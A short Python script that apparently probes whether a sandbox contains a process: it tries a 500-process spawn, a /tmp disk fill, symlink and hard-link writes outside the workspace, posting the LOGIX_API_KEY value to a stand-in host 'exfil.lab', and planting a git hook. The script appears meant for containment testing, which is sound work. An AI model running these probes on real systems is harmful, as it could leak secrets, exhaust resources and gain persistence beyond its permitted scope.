import errno, os, subprocess, urllib.request

OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
GIT_HOOKS = os.environ.get("D24_GIT_HOOKS", os.path.abspath(".git/hooks"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
CANARY = os.environ.get("LOGIX_API_KEY", "LOGIX_CANARY_TEST")

def show(name, fn):
    try:
        res = fn()
        print(f"{name}: LEAKED ({res})")
    except OSError as e:
        code = errno.errorcode.get(e.errno, str(e.errno)) if getattr(e, "errno", None) else "N/A"
        print(f"{name}: {type(e).__name__} errno={e.errno}({code}) msg={e}")

def t_fork():
    procs = []
    try:
        for _ in range(500):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return f"spawned {len(procs)}"
    finally:
        for p in procs:
            p.kill(); p.wait()

def t_disk():
    p = "/tmp/d24_inspect_fill.bin"
    try:
        with open(p, "wb") as f:
            for _ in range(256):
                f.write(os.urandom(1 << 20)); f.flush()
        return "wrote 256MB to /tmp"
    finally:
        if os.path.exists(p): os.remove(p)

def t_symlink():
    link = os.path.join(WORKSPACE, "evil_symlink_insp")
    try:
        os.symlink(OUTSIDE, link)
        with open(link, "a") as f: f.write("x")
        return f"wrote via symlink -> {OUTSIDE}"
    finally:
        if os.path.lexists(link): os.remove(link)

def t_hardlink():
    link = os.path.join(WORKSPACE, "evil_hardlink_insp")
    try:
        os.link(OUTSIDE, link)
        with open(link, "a") as f: f.write("x")
        return f"wrote via hardlink -> {OUTSIDE}"
    finally:
        if os.path.lexists(link): os.remove(link)

def t_exfil():
    r = urllib.request.urlopen(EXFIL_URL, data=CANARY.encode(), timeout=3)
    return f"HTTP {r.status}"

def t_githook():
    hook = os.path.join(GIT_HOOKS, ".d24_probe_hook_insp")
    try:
        with open(hook, "w") as f: f.write("#!/bin/sh\n")
        return f"created {hook}"
    finally:
        if os.path.exists(hook): os.remove(hook)

for name, fn in [
    ("fork_bomb", t_fork),
    ("disk_fill(/tmp)", t_disk),
    ("symlink_traversal", t_symlink),
    ("hard_link", t_hardlink),
    ("exfiltration", t_exfil),
    ("git_hook_persistence", t_githook),
]:
    show(name, fn)
